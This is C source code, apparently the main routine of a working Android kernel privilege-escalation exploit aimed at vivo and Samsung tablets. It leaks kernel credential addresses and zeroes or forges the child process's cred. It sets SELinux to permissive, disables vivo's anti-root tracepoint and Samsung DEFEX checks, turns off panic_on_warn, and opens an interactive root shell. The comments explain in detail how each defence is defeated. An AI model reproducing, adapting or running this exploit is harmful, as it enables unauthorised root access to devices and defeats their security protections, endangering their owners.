            logf("[!] chmod 0666 %s failed errno=%d\n", paths[i], errno);
        else
            logf("[+] %s is 0666\n", paths[i]);
    }
}

static int is_nested_child(int argc, char **argv)
{
    return (argc > 0 && argv[0] && argv[0][0] == '\0') ||
           (argc > 1 && !strcmp(argv[1], "wait"));
}

int main(int argc, char **argv)
{
    unsigned char *raw;
    int shell_mode = 0, leak_only = 0, ids_only = 0;
    const char *conf_path = NULL, *mode = NULL;
    int app_protocol = 0;
    int argi = 1;

    setvbuf(stdout, NULL, _IONBF, 0);
    log_open(argc, argv);
    if (!is_nested_child(argc, argv))
        prepare_step_files();
    log_durable();
    /*
     * v27: before anything touches the kernel, pull in whatever the
     * previous boot left behind.  If the last run panicked, the panic
     * text is in here and the rest of this run is unnecessary.
     */
    if (!is_nested_child(argc, argv))
        harvest_previous_crash();
    logf("=== start pid=%d argc=%d argv0=\"%s\" argv1=\"%s\" ===\n",
         getpid(), argc,
         argc > 0 && argv[0] ? argv[0] : "(null)",
         argc > 1 ? argv[1] : "(none)");
    /*
     * v22: put the log file and its directory entry on the disk before the
     * first thing that can touch the kernel.  After this call, "the
     * exploit started" is provable from the device alone, even if the
     * next instruction panics it.
     */
    log_durable();
    if (argc > 1 && !strcmp(argv[1], "wait"))
        return wait_child_main(argc > 2 ? argv[2] : "verify",
                               argc > 3 && !strcmp(argv[3], "samsung"));

    /*
     * The trigger re-execs this binary with argv[0]="" purely to consume the
     * execve.  Stay alive instead of exiting immediately: killer_fn SIGKILLs
     * the group as soon as the exec'ing tid disappears, so the parent
     * observes CLD_KILLED deterministically instead of racing our own exit
     * (a CLD_EXITED would send the plant down the "harmless retry" path).
     * The wait is bounded so a failed killer cannot leave an orphan behind.
     */
    if (argv[0] && argv[0][0] == '\0')
    {
        struct timespec ts = {.tv_sec = 10, .tv_nsec = 0};

        while (nanosleep(&ts, &ts) && errno == EINTR)
            ;
        _exit(42);
    }

    detect_device();

    while (argi < argc)
    {
        if (!strcmp(argv[argi], "--conf"))
        {
            if (argi + 1 >= argc)
            {
                print_usage(argv[0]);
                return 1;
            }
            conf_path = argv[argi + 1];
            argi += 2;
        }
        else if (!strcmp(argv[argi], "--protocol"))
        {
            if (argi + 1 >= argc)
            {
                print_usage(argv[0]);
                return 1;
            }
            app_protocol = atoi(argv[argi + 1]);
            argi += 2;
        }
        else if (!strcmp(argv[argi], "--opt"))
        {
            g_opt_writes = 1;
            argi++;
        }
        else if (!strcmp(argv[argi], "--samsung"))
        {
            g_samsung_stage = 1;
            argi++;
        }
        else
        {
            break;
        }
    }
    if (argi < argc)
        mode = argv[argi++];

    /*
     * v26: the nested child is exec'd as
     *     {"/proc/self/exe", "wait", "kern", ...}
     * so argv[1] is "wait" and the mode parse below never sees "kern".
     * The child therefore ran with the throttled log sync: every line it
     * wrote after the cred swap stayed in the page cache and was lost
     * when the tablet went down.  That is why v25's log stops at
     * "status caps" and never says where the child died.
     *
     * Pick the kern flags up here so the child's own log is on disk line
     * by line and the next crash names itself.
     */
    if (mode && !strcmp(mode, "wait"))
    {
        int k = argi;

        while (k < argc && argv[k] && !strcmp(argv[k], "kern"))
        {
            g_kern_stage = 1;
            g_fake_stage = 1;
            g_fsync_each = 1;
            g_note_log_only = 1;
            k++;
        }
    }

    if (mode)
    {
        if (!strcmp(mode, "shell"))
            shell_mode = 1;
        else if (!strcmp(mode, "leak"))
            leak_only = 1;
        else if (!strcmp(mode, "permissive"))
            g_selinux_target = 1;
        else if (!strcmp(mode, "ids"))
            ids_only = 1;
        else if (!strcmp(mode, "probe"))
            g_probe = 1;
        else if (!strcmp(mode, "fake"))
            g_fake_stage = 1;
        else if (!strcmp(mode, "kern"))
        {
            g_fake_stage = 1;
            g_kern_stage = 1;
            g_fsync_each = 1;
        }
        else if (!strcmp(mode, "cpu") && argi < argc)
            g_cpu = atoi(argv[argi]);
    }

    /*
     * A missing conf means an old app.  A protocol that is present but below
     * APP_PROTOCOL catches a build that learned --conf before this handshake.
     * Protocol 0 is a manual `--conf <file>` invocation (used for probing),
     * which is allowed.
     */
    if (!conf_path || (app_protocol > 0 && app_protocol < APP_PROTOCOL))
    {
        old_app_notice(app_protocol);
        return EXIT_OLD_APP;
    }
    if (load_conf(conf_path))
        return 1;
    if (g_samsung_stage)
    {
        if (!g_cfg.samsung_mode)
        {
            fprintf(stderr,
                    "[-] --samsung requires a samsung_mode=1 profile\n");
            return 1;
        }
        if (!g_fake_stage && !g_selinux_target && !g_probe && !leak_only &&
            !ids_only && !(mode && (!strcmp(mode, "target") ||
                                    !strcmp(mode, "selfcheck"))))
        {
            fprintf(stderr, "[-] --samsung supports "
                    "fake|permissive|leak|probe|ids|target|selfcheck\n");
            return 1;
        }
    }
    logf("[+] device=%s kernel=%s pagesize=%ld profile=%s conf=%s\n",
         g_device, g_kernel, sysconf(_SC_PAGESIZE), g_tgt->name, conf_path);
    if (g_samsung_stage)
        logf("[+] samsung endgame enabled (package=%s defex=%#llx)\n",
             g_cfg.samsung_package, DEFEX_CREDS_HASH_STATIC);

    /* Lets the app confirm a downloaded binary targets this exact build.
     * Keep target=lynx for the app's existing check. */
    if (mode && !strcmp(mode, "selfcheck"))
        return selfcheck_profile() ? 1 : 0;
    if (mode && !strcmp(mode, "target"))
    {
        printf("target=lynx\ndevice=%s\nkernel=%s\npagesize=%lu\n"
               "profile=%s\nconf=%s\ntimer_site=%#llx\nprotocol=%d\n"
               "samsung=%d\n%s\n%s\n",
               g_device, g_kernel, (unsigned long)PAGE, g_tgt->name,
               conf_path, (unsigned long long)STATIC_TIMER_SITE,
               APP_PROTOCOL, g_cfg.samsung_mode, TIMER_PROTOCOL_MARKER,
               TIMER_SAMSUNG_MARKER);
        return 0;
    }

    /*
     * v16: mmap, not malloc.  The freezer can then hand the pages back
     * to the kernel with a single SIGUSR1 instead of leaving them in the
     * allocator with their swap entries attached.
     */
    raw = mmap(NULL, 48u << 20, PROT_READ | PROT_WRITE,
               MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (raw == MAP_FAILED)
        return 1;
    g_scratch = raw;
    g_scratch_len = 48u << 20;
    signal(SIGUSR1, release_scratch);

    {
        struct rlimit rl;

        if (!getrlimit(RLIMIT_NOFILE, &rl))
        {
            unsigned long long before = (unsigned long long)rl.rlim_cur;
            unsigned long long hard = (unsigned long long)rl.rlim_max;

            rl.rlim_cur = rl.rlim_max;
            if (rl.rlim_cur > 65536)
                rl.rlim_cur = 65536;
            if (setrlimit(RLIMIT_NOFILE, &rl))
                logf("[!] rlimit raise failed errno=%d\n", errno);
            /*
             * v19: log the limit next to the live descriptor count.
             * The v18 leak was invisible because nothing counted.
             */
            logf("[+] nofile soft %llu -> %llu (hard %llu) fds=%d\n", before,
                 rlimit_nofile(), hard, count_open_fds());
        }
    }

    g_cpu = pin_trigger_cpu(g_cpu);
    logf("[+] pid=%d cpu=%d mode shell=%d fake=%d probe=%d leak=%d ids=%d\n",
         getpid(), g_cpu, shell_mode, g_fake_stage, g_probe, leak_only,
         ids_only);
    /* The Pixel default is 7 KB per CPU; the trace reads need 8 MB. */
    if (wr(TR "/buffer_size_kb", "8192\n"))
        logf("[!] buffer_size_kb write failed\n");
    enable_events();
    kick_rss();
    usleep(50000);

    if (discover_page_types(raw) != 0)
        return 1;
    if (ids_only)
        return 0;
    if (g_probe)
    {
        run_probe(raw);
        return 0;
    }

    g_base = calibrate_base(raw);
    if (!g_base)
    {
        logf("[-] base calibration failed\n");
        return 1;
    }
    prefill_timers(PREFILL_TIMERS);

    if (!g_probe)
    {
        /*
         * v16: inside an interactive 'adb shell' the device shell already
         * owns a pty, so the child can inherit it as it is.  Building a
         * second pty and relaying it would echo every keystroke twice and
         * cost job control.  The internal pty stays as the fallback for a
         * run without a tty.
         */
        g_stdout_is_tty = (isatty(STDIN_FILENO) && isatty(STDOUT_FILENO));
        if (g_stdout_is_tty)
            logf("[+] stdio is a tty; the child inherits it\n");
        if (!g_stdout_is_tty &&
            pty_open(&g_pty_master, &g_pty_slave) == 0)
        {
            g_use_pty = 1;
            logf("[+] pty ready master=%d slave=%s\n", g_pty_master,
                 ptsname(g_pty_master));
        }
        else if (!g_stdout_is_tty)
        {
            logf("[!] pty setup failed (%s); plain pipes only\n",
                 strerror(errno));
        }
        if (shell_mode && !isatty(STDIN_FILENO))
            logf("[!] stdin is not a tty.  An interactive root shell needs\n"
                 "[!] one: start this from an interactive 'adb shell' on\n"
                 "[!] the tablet, not from 'adb shell <command>'.  Without\n"
                 "[!] a tty the child prints ROOT_SHELL_OK and exits.\n");
    }

    pid_t C = -1;
    int go_fd = -1, st_fd = -1;
    unsigned long long R = leak_cred(raw, &C, &go_fd, &st_fd, shell_mode,
                                     &g_child_task);
    if (!R)
    {
        logf("[-] cred leak failed\n");
        return 1;
    }
    logf("[+] child=%d cred=%#llx target=%#llx\n", C, R, R + 8);
    /*
     * The child holds its own copy of the pty slave (fd 9).  Drop ours, or
     * the master never reports EOF and the relay would keep spinning after
     * the shell exits.
     */
    if (g_pty_slave >= 0)
    {
        close(g_pty_slave);
        g_pty_slave = -1;
    }
    if (leak_only)
    {
        close(go_fd);
        close(st_fd);
        kill(C, SIGKILL);
        waitpid(C, NULL, 0);
        logf("[+] leak-only run complete\n");
        return 0;
    }
    if (g_fake_stage && !g_kern_stage)
        write_ksu_script();
    /* v19: g_pool alternates between the two pools on every reset. */
    ensure_raw();

    if (g_selinux_target)
    {
        /*
         * SELinux is the only thing a uid-0 shell without capabilities
         * cannot switch off through /sys/fs/selinux.  Clear the kernel's
         * enforcing flag with one plant (fresh process, so this is the
         * first write of the run), leaving a later uid-0 shell able to
         * rewrite /data/property/persistent_properties.
         */
        struct plant_res r;

        memset(&r, 0, sizeof(r));
        for (int a = 0; a < 3 && !r.ok; a++)
        {
            logf("[+] permissive plant attempt %d/3\n", a + 1);
            /* Fresh queues per attempt: a retry that starts inside the
             * previous attempt's full queues sends only EAGAIN and can never
             * reclaim the freed slab. */
            pool_reset();
            run_plant(0, 1, 0, &r, raw);
        }
        if (!r.ok)
            park_forever("selinux write failed");
        logf("[+] permissive done\n");
        close(go_fd);
        close(st_fd);
        kill(C, SIGKILL);
        waitpid(C, NULL, 0);
        return 0;
    }

    if (!g_fake_stage)
    {
        /*
         * vivo 6.1: setuid(0) killed the child inside the kernel.  With
         * only uid patched to 0, old and new cred still differ in
         * euid/egid/fsuid/fsgid, so __sys_setuid() runs the LSM
         * transition and commit_creds() takes the set_dumpable()/
         * key_fsuid_changed() path -- the child never comes back.
         *
         * Zero the whole uid/gid block first: uid, gid, suid, sgid,
         * euid, egid, fsuid, fsgid (cred+0x04 .. cred+0x24) so that
         * setresgid(0) and setuid(0) are true no-ops: no permission
         * check, no LSM transition, no kill.
         *
         * The write target must also be a benign rb_node.  rb_erase()
         * with parent == 0 (our zero write) republishes the target as the
         * victim's timer-tree root, and the exit path keeps walking that
         * tree: it reads target+0x00 (parent_color), target+0x08
         * (rb_right) and target+0x10 (rb_left) as pointers.  If any of
         * them is 2000 the kernel dereferences it and panics (that is
         * what killed the first v3 run at the reap of plant 1).
         *
         * So clear the block from the tail to the head, so that every
         * target always sits in an all-zero neighbourhood:
         *   fsuid/fsgid  (cred+0x1c)  needs securebits (0x24) == 0
         *   euid /egid   (cred+0x14)  needs fsuid    (0x1c) == 0
         *   suid/sgid   (cred+0x0c)  needs euid     (0x14) == 0
         *   uid /gid    (cred+0x04)  needs suid     (0x0c) == 0
         * securebits (cred+0x24) is cleared first when it is not already
         * 0; the capability words at 0x28.. are 0, so that target is
         * benign as well.
         */
        /*
         * No vr bypass write here: it would store the value 0 into a
         * kernel global and the exit path would walk the resulting fake
         * tree root.  The anti-root is handled on the child side instead -
         * the child never calls setuid()/setresgid(), so commit_creds()
         * never runs and vr.ko never tags the task.
         */

        /*
         * v16: a WARN must not be able to take the device down.  See
         * ensure_panic_on_warn_zero() - the write only happens when the
         * sysctl is actually 1.
         */
        if (ensure_panic_on_warn_zero(raw))
            logf("[!] panic_on_warn is still %d; a kernel warning may\n"
                 "[!] reboot the device\n", read_panic_on_warn());
        /*
         * v17: SELinux permissive before the cred write, like the public
         * ports.  A uid-0 shell in the shell domain is DAC root but still
         * confined by SELinux; permissive turns it into a real root.  A
         * miss is not fatal: the shell still works, it is just confined.
         */
        if (make_selinux_permissive(raw))
            logf("[!] SELinux is still enforcing; the root shell will be\n"
                 "[!] confined to the shell domain\n");
        /*
         * v18: vivo's vr.ko kills uid-0 tasks from a
         * __tracepoint_sys_exit probe.  The cred zeroing happens inside
         * the exit path of the plant's target, so the same exit that
         * makes the handshake child uid 0 is the exit that fires the
         * probe - and the probe kills the child we just made root.  That
         * is why the child died silently right after the wake, with a
         * normal exit status, on every run so far.
         *
         * Nulling the tracepoint's funcs list stops every sys_exit
         * probe for the rest of the boot.  This is the one store the
         * public PD2571 chain uses on this exact kernel line.
         */
        if (defeat_vr(raw))
            logf("[!] vr bypass missed; anti-root may still kill the\n"
                 "[!] child as soon as it becomes uid 0\n");
        else
            logf("[+] vr anti-root bypass installed (sys_exit probes off)\n");
        log_mem_snapshot("before-cred");
        if (zero_child_cred(R, C, raw))
            park_forever("uid block zeroing failed");
        /*
         * v16: the zero path pins nothing.  Once the stale node was
         * erased the spray page is not referenced by anybody, so the
         * queued skbuffs (a few hundred MB) can go back to the buddy
         * allocator before the user starts typing at the shell.
         */
        pool_reset();
        logf("[+] spray pool released\n");
        log_mem_snapshot("after-cred");
    }
    else
    {
        struct plant_res fc;

        if (!g_child_task)
            park_forever("child task not leaked");
        memset(&fc, 0, sizeof(fc));
        if (!g_slide)
            park_forever("no KASLR slide");
        if (g_samsung_stage)
        {
            /*
             * Samsung DEFEX: task_defex_check_creds() looks this pid up in
             * creds_fast_hash and compares the stored uid with the forged
             * one.  A NULL bucket entry makes get_task_creds() return uid 0,
             * which matches the forged cred, so the violation check passes.
             * Clear it before the cred swap, in the same order as the
             * tested SamTimer chain; the child is still blocked on the go
             * pipe, so it cannot be checked before this write lands.
             */
            if (stage_write(DEFEX_CREDS_HASH_STATIC + g_slide +
                                (unsigned long long)C * 8,
                            0, "defex_hash", raw, NULL))
                park_forever("defex hash clear failed");
            logf("[+] DEFEX creds_hash[%d] cleared\n", C);
        }
        /*
         * Point task->cred at the fake cred inside the reclaimed page.  The
         * fake cred sits at node+0x18, so rb_erase publishes it through
         * *target while its own stores land on gid/suid, which
         * posix_cpu_timers_exit then zeroes.  euid and the capability set
         * are never touched, so only uid needs the explicit repair write.
         *
         * A plant only proves that the victim slab was reclaimed; the stale
         * rb_erase may have run before our payload was in place.  The child
         * is still blocked on the go pipe, so its /proc uid is the ground
         * truth: retry the cred swap until the child really runs as uid 0.
         */
        {
            unsigned long long fake_addr;

            /*
             * SELinux has to be permissive before the child acts: the
             * forged cred carries a blob we filled ourselves and it does
             * not land in selinux's slot of the stacked LSM blob, so an
             * enforcing kernel makes every child syscall fail and the
             * report never reaches the parent.  state-7 (not state) keeps
             * the initialized flag and the policycap bytes intact.
             */
            if (!g_slide)
                park_forever("no KASLR slide");
            /*
             * No SELinux write and no vr bypass here: both would write the
             * value 0 into a kernel global.  A zero value makes rb_erase
             * treat the stale node as parentless, so it publishes our target
             * as the timer tree root, and posix_cpu_timers_exit then walks
             * that target as an rb_node and dereferences target+8.  Every
             * write below carries a non-zero value instead, which keeps the
             * tree root intact and the exit path untouched.
             */

            /*
             * One swap up front.  /proc/<pid>/status reports real_cred, a
             * different pointer than task->cred, so the old /proc check
             * could never confirm a swap that actually worked.  The child
             * itself is the ground truth: the handshake below asks for its
             * own uid and retries the swap when it is still not root.
             */
            /*
             * v20: the two kernel-global writes come first, exactly like in
             * the zeroing endgame.  Both are mode-0 writes that the v19 run
             * already proved safe on this device:
             *
             *   - SELinux permissive: insurance.  The fake cred carries the
             *     kernel sid (task_security_struct.sid = 1, verified in this
             *     device's BTF at offset +4), but if that blob were ever
             *     misread, a permissive kernel keeps working instead of
             *     denying every syscall.
             *   - the vr bypass: required.  vivo's vr.ko tags a task that
             *     owns uid 0 in commit_creds() and kills it from a
             *     __tracepoint_sys_exit probe.  The worker forks out of the
             *     zeroed child, and the fork's copy_creds() runs
             *     commit_creds() with uid 0, so the worker gets tagged and
             *     has to survive its own exit.
             */
            if (g_kern_stage)
            {
                if (ensure_panic_on_warn_zero(raw))
                    logf("[!] panic_on_warn is still %d; a kernel warning "
                         "may reboot the device\n", read_panic_on_warn());
                if (make_selinux_permissive(raw))
                    logf("[!] SELinux is still enforcing; the kernel domain "
                         "sid still bypasses it\n");
                else
                    logf("[+] permissive done (kern mode)\n");
                if (defeat_vr(raw))
                    logf("[!] vr bypass missed; the worker may be killed on "
                         "exit\n");
                else
                    logf("[+] vr anti-root bypass installed "
                         "(sys_exit probes off)\n");
            }
            if (stage_write(g_child_task + OFF_TASK_CRED, 2, "fake_cred",
                            raw, &fc))
                park_forever("fake cred write failed");
            fake_addr = fc.A;
            logf("[+] fake cred A=%#llx written to task->cred=%#llx\n",
                 fake_addr, g_child_task + OFF_TASK_CRED);
            log_sync_now();
            /*
             * v25: reset the victim's timer tree.
             *
             * The fake-cred plant publishes a stale rb_node whose
             * parent_colour is the fake cred's address, and the
             * erase leaves that node in the tree: the write went to
             * the fake cred instead of to the real parent.  The node
             * stays reachable, and the next walk of that tree
             * relinks the fake cred as an rb_node - an 8 byte store
             * at fake+0, the usage/uid word.  That corrupts the uid
             * the child needs, and a walk that follows the fake
             * cred's rb_right (the write target, a user space
             * address) is what can take the tablet down.
             *
             * A zero write has parent == 0, so rb_erase replaces
             * the tree root with its target.  One zero write at
             * fake+8 therefore does two things at once: it clears
             * the gid/suid word the side effect polluted, and it
             * re-roots the tree, so the stale node - and with it the
             * fake cred - becomes unreachable.  The word at the new
             * root is zero, so the exit path stops right there.
             *
             * The child is still blocked on the go pipe, so the
             * fake cred is not in use while this runs.
             */
            if (stage_write(fc.A + CRED_GID_OFF, 0, "tree_reset",
                            raw, NULL))
                park_forever("timer tree reset failed");
            logf("[+] timer tree reset; the new root is %#llx\n",
                 fc.A + CRED_GID_OFF);
            log_sync_now();

            /*
             * task->real_cred must point at the very same struct.
             * /proc/<pid>/status reports real_cred, and commit_creds()
             * carries BUG_ON(task->cred != task->real_cred) on this
             * kernel, so a half done swap looks like "the write never
             * landed" and kills the child inside the kernel.
             */
            /*
             * task->real_cred is deliberately left alone.  commit_creds()
             * on this kernel carries BUG_ON(task->cred != task->real_cred),
             * so a task whose two pointers differ may not commit creds.
             * The child never does: it only forks, and the forked worker
             * gets a fresh cred from copy_creds(), which sets both
             * pointers to the same copy.  The worker then execs the shell
             * with cred == real_cred, so its commit_creds() is fine.
             *
             * Writing real_cred as well is not an option: the second
             * plant would have to publish a non-zero value, and rb_next()
             * then walks into the fake cred and relinks it, which
             * corrupts the uid word the child needs.
             */

            /*
             * No uid repair is needed: the erase only dirties the gid/suid
             * word at fake+8, and the exit loop zeroes node+0x20, which is
             * that same word.  The uid word at fake+4 keeps the zero the
             * payload wrote there.
             */
        }
        logf("[+] fake cred A=%#llx selinux_state=%#llx\n", fc.A,
             SELINUX_STATE_STATIC + g_slide);
        /*
         * The two optional kernel-global writes are mode-0 writes, and a
         * mode-0 write needs parent == 0, which makes rb_erase publish the
         * target as the victim's timer-tree root.  The exit path then
         * walks that fake node, so the 24 bytes around the target must be
         * zero -- they are not under our control for a kernel global.
         * Skip both by default; the fake cred already carries the kernel
         * SELinux sid, so a root shell does not need them.
         */
        if (g_opt_writes)
        {
            /*
             * Optional: clear the function list of the sys_exit
             * tracepoint so that vivo's anti-root module cannot kill the
             * tagged task when it exits.  The commit_creds() hook only
             * tags the task, the kill comes from the sys_exit probe, so
             * the shell works either way and this is only worth an extra
             * plant if the shell dies on exit.
             *
             * There is no SELinux permissive write here any more: writing
             * into selinux_state can clear its initialized flag, and a
             * kernel without a loaded policy aborts every app it forks,
             * which reboots the device.  The fake cred carries the kernel
             * SELinux sid instead, so no policy change is needed.
             */
            if (defeat_vr(raw))
                logf("[!] vr bypass missed; continuing anyway\n");
            else
                logf("[+] vr anti-root bypass installed\n");
        }
        else
        {
            logf("[+] skipping the optional vr bypass write\n");
        }
        if (g_samsung_stage)
        {
            /*
             * SamTimer repairs uid/euid after the erase.  The conf-driven
             * fake-cred payload already zeroes both, but the repair is cheap
             * and keeps the Samsung path identical to the tested chain.
             */
            if (stage_write(fc.A + CRED_UID_OFF, 0, "fake_uid", raw, NULL))
                park_forever("fake uid fix failed");
            if (stage_write(fc.A + CRED_EUID_OFF, 0, "fake_euid", raw, NULL))
                park_forever("fake euid fix failed");
        }
    }
    log_proc_ids(C);
    log_proc_read(C, "status");
    logf("[+] cred writes landed, waking child\n");
    /* v15: a dead child makes the go pipe unwritable; EPIPE must not
     * take the parent down with it. */
    (void)signal(SIGPIPE, SIG_IGN);
    logf("[v15] handshake: A wake, report, R re-report, X release\n");

    if (write(go_fd, "A", 1) != 1)
        logf("[!] child wake write failed\n");

    {
        struct child_report rep;
        int ok = 0;
        int round;
        int child_dead = 0;

        memset(&rep, 0, sizeof(rep));
        for (round = 0; round < 6; round++)
        {
            struct pollfd pf = {.fd = st_fd, .events = POLLIN};
            ssize_t rn = -1;

            /*
             * v14: relay the pty during the handshake and watch the
             * child.  The old code started the relay only after the
             * handshake, so the child was invisible while it waited,
             * and a child that died there was only noticed as an EOF
             * on the report pipe 30 s later.
             */
            pty_drain();
            /*
             * v18: 2 s instead of 30 s.  The child either reports or
             * dies within a second of the wake; a 30 s poll hid that
             * behind a minute of silence.
             */
            {
                int pr = poll(&pf, 1, 2000);

                if (pr > 0)
                    rn = read_full(st_fd, &rep, sizeof(rep));
                else
                    logf("[v26] handshake round %d: still no report "
                         "(poll=%d)\n", round, pr);
            }
            pty_drain();
            {
                int cst = 0;
                pid_t cw = waitpid(C, &cst, WNOHANG);

                if (cw == C && !(rn == (ssize_t)sizeof(rep) &&
                                   rep.magic == CHILD_MAGIC))
                {
                    if (WIFSIGNALED(cst))
                        logf("[!] child died from signal %d (%s)\n",
                             WTERMSIG(cst), sig_name(WTERMSIG(cst)));
                    else
                        logf("[!] child exited with code %d\n",
                             WEXITSTATUS(cst));
                    log_child_step();
                    /*
                     * v18: the kernel log tells us what killed the
                     * child.  SELinux is permissive since the last
                     * run, so dmesg is readable from the shell domain
                     * now - the next failure explains itself.
                     */
                    log_kernel_tail("klog");
                    child_dead = 1;
                    break;
                }
            }
            if (rn == (ssize_t)sizeof(rep) && rep.magic == CHILD_MAGIC)
            {
                logf("[+] child report uid=%d euid=%d setuid(0)=%d errno=%d "
                     "resuid=%d/%d/%d\n",
                     rep.uid, rep.euid, rep.setuid_ret, rep.setuid_errno,
                     rep.ruid, rep.reuid, rep.rsuid);
                log_sync_now();
                log_child_step();
                ok = 1;
                /*
                 * v25: in the fake-cred endgame the child's
                 * objective cred is untouched, so CapEff is 0 by
                 * design.  The gate is the subjective cred: the
                 * three bounding-set bits the child read back
                 * with prctl(PR_CAPBSET_READ).
                 */
                if (g_fake_stage &&
                    (rep.cap_module != 1 || rep.cap_dac != 1 ||
                     rep.cap_admin != 1))
                {
                    logf("[!] child capability proof missing "
                         "(module=%d dac=%d admin=%d); the planted "
                         "cred is not live - not releasing it\n",
                         rep.cap_module, rep.cap_dac, rep.cap_admin);
                    log_sync_now();
                    close(go_fd);
                    park_forever("child capability proof missing");
                }
                if (rep.uid == 0 || rep.euid == 0)
                {
                    /* The child may already be gone: it execs the
                     * shell as soon as it is released and the shell
                     * exits on its own.  Release it anyway. */
                    int cst = 0;
                    pid_t cw = waitpid(C, &cst, WNOHANG);

                    if (cw == C)
                    {
                        if (WIFSIGNALED(cst))
                            logf("[!] child died from signal %d (%s)\n",
                                 WTERMSIG(cst), sig_name(WTERMSIG(cst)));
                        else
                            logf("[!] child exited with code %d\n",
                                 WEXITSTATUS(cst));
                        child_dead = 1;
                    }
                    break;
                }
                logf("[!] child is not uid 0 yet (uid=%d euid=%d)\n", rep.uid,
                     rep.euid);
                if (!g_fake_stage)
                {
                    /*
                     * v13: the cred write did not take, or the report
                     * was the stale one the child sent at startup.
                     * Re-apply the zeroing and ask for a fresh report
                     * instead of giving up after the first round.
                     */
                    logf("[+] re-zeroing the child cred (round %d)\n",
                         round + 1);
                    if (zero_child_cred(R, C, raw))
                    {
                        close(go_fd);
                        park_forever("uid block zeroing failed");
                    }
                }
                else
                {
                    struct plant_res fc2;

                    memset(&fc2, 0, sizeof(fc2));
                    if (stage_write(g_child_task + OFF_TASK_CRED, 2, "fake_cred",
                                    raw, &fc2))
                        park_forever("fake cred write failed");
                    logf("[+] fake cred A=%#llx rewritten, asking the child to "
                         "re-report\n", fc2.A);
                }
                if (write(go_fd, "R", 1) != 1)
                    break;
                continue;
            }
            logf("[!] child report missing (n=%zd)\n", rn);
            log_proc_ids(C);
            log_proc_read(C, "status");
            log_proc_read(C, "wchan");
            log_child_step();
            log_proc_read(C, "syscall");
            log_proc_read(C, "stack");
            {
                char out[4096];

                if (run_sh("dmesg 2>/dev/null | tail -60", out, sizeof(out)) > 0)
                    logf("%s", out);
            }
            logf("[!] child state dumped\n");
            break;
        }
        close(st_fd);
        if (child_dead)
        {
            close(go_fd);
            if (ok)
                park_forever("child reported uid 0 and then died");
            park_forever("child died before it could report");
        }
        if (!ok)
        {
            close(go_fd);
            /*
             * v26: the handshake ran out of rounds.  Capture the kernel
             * ring buffer before parking: the child is stuck somewhere
             * and the kernel log says where.
             */
            log_kernel_tail("klog");
            park_forever("child did not report after the wake");
        }
        if (rep.uid != 0 && rep.euid != 0)
        {
            logf("[!] child is not root (uid=%d euid=%d); not releasing it\n",
                 rep.uid, rep.euid);
            close(go_fd);
            park_forever("child did not reach uid 0");
        }
        logf("[+] child confirmed uid=0; releasing it\n");
        log_sync_now();
        /*
         * v17: the terminal belongs to the root shell from here on.
         * Keep the exploit log in the log file only.
         */
        g_log_stdout = 0;
        if (write(go_fd, "X", 1) != 1)
            logf("[!] child release write failed\n");
        close(go_fd);
    }

    {
        int st = 0;
        int got = 0;
        int stdin_live = 1;
        long t0 = now_ms();
        /*
         * v16: with a tty the child is a live root shell the user types
         * into; it may stay up for minutes.  The 15 s budget only fits
         * the pipe mode, where the child runs one command and exits.
         */
        long deadline = (g_use_pty || g_stdout_is_tty) ? 3600000L : 15000L;

        while (now_ms() - t0 < deadline)
        {
            pid_t w = waitpid(C, &st, WNOHANG);

            if (w == C)
            {
                if (WIFSIGNALED(st))
                    logf("[!] child exited: signal %d (%s)\n",
                         WTERMSIG(st), sig_name(WTERMSIG(st)));
                else
                    logf("[!] child exited: code %d\n",
                         WEXITSTATUS(st));
                /*
                 * v17: a shell that dies within four seconds never got
                 * a terminal - 'sh -i' read EOF and left.  Say so, and
                 * say what to run instead, instead of leaving the user
                 * with a dead session and no explanation.
                 */
                if (now_ms() - t0 < 4000)
                {
                    logf("[!] the shell died immediately: it had no tty.\n");
                    logf("[!] run it from an interactive 'adb shell' on the\n");
                    logf("[!] tablet (adb shell, then the command), not from\n");
                    logf("[!] 'adb shell <command>'.\n");
                }
                got = 1;
                break;
            }
            if (w < 0)
                break;
            if (!g_use_pty)
            {
                usleep(200000);
                continue;
            }
            {
                struct pollfd pf[2];
                int n;

                pf[0].fd = g_pty_master;
                pf[0].events = POLLIN;
                pf[0].revents = 0;
                pf[1].fd = STDIN_FILENO;
                pf[1].events = stdin_live ? POLLIN : 0;
                pf[1].revents = 0;
                n = poll(pf, 2, 200);
                if (n <= 0)
                    continue;
                if (pf[0].revents & (POLLIN | POLLHUP | POLLERR))
                {
                    char buf[4096];
                    ssize_t r = read(g_pty_master, buf, sizeof(buf));

                    if (r > 0)
                        (void)!write(STDOUT_FILENO, buf, (size_t)r);
                    else if (r == 0)
                        break;
                    else if (errno == EINTR)
                        continue;
                    else
                        break;   /* EIO: the child closed the pty */
                }
                if (stdin_live && (pf[1].revents & (POLLIN | POLLHUP | POLLERR)))
                {
                    char buf[4096];
                    ssize_t r = read(STDIN_FILENO, buf, sizeof(buf));

                    if (r > 0)
                        (void)!write(g_pty_master, buf, (size_t)r);
                    else if (r == 0)
                        stdin_live = 0;
                    else if (errno != EINTR)
                        stdin_live = 0;
                }
            }
        }
        if (got)
        {
            if (WIFEXITED(st))
                logf("[+] child exited code=%d status=%#x\n", WEXITSTATUS(st), st);
            else if (WIFSIGNALED(st))
                logf("[+] child killed by signal=%d status=%#x\n",
                     WTERMSIG(st), st);
            else
                logf("[+] child status=%#x\n", st);
        }
        else
        {
            logf("[!] child still alive after 15s; dumping state\n");
            log_proc_ids(C);
            log_proc_read(C, "wchan");
            log_proc_read(C, "syscall");
            log_proc_read(C, "stack");
        }
    }
    dump_file("/data/local/tmp/child_step.txt");
    dump_file("/data/local/tmp/root_proof.txt");
    if (g_fake_stage)
        park_forever("fake cred page held; reboot to clean");
    if (g_held)
        park_forever("root shell finished; failed-plant zombies are held");
    logf("[+] done\n");
    return 0;
}
